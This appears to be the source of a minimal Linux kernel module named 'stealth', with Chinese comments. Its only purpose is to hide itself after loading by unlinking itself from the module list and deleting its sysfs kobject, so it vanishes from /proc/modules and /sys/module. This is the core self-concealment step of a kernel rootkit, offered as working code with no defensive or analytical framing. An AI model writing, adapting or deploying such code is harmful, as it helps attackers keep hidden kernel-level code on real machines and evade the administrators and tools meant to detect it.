// stealth.c v1 —— 最小可验证版本
// 只做一件事：模块自隐藏（从 /proc/modules 和 /sys/module 消失）
// 不依赖 kprobe / fs / 任何可能不存在的符号
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>

static bool self_hidden;

static int __init stealth_init(void)
{
    pr_info("stealth: [1] init start\n");

    /* 从 /proc/modules 摘除 */
    list_del(&THIS_MODULE->list);
    pr_info("stealth: [2] list_del done\n");

    /* 从 /sys/module 摘除 */
    kobject_del(&THIS_MODULE->mkobj.kobj);
    pr_info("stealth: [3] kobject_del done\n");

    self_hidden = true;
    pr_info("stealth: [OK] 模块已隐藏 (self_hidden=%d)\n", self_hidden);
    return 0;
}

static void __exit stealth_exit(void)
{
    pr_info("stealth: exit\n");
}

module_init(stealth_init);
module_exit(stealth_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("local");
MODULE_DESCRIPTION("kernel stealth module v1 - self hide only");
MODULE_VERSION("1.0");
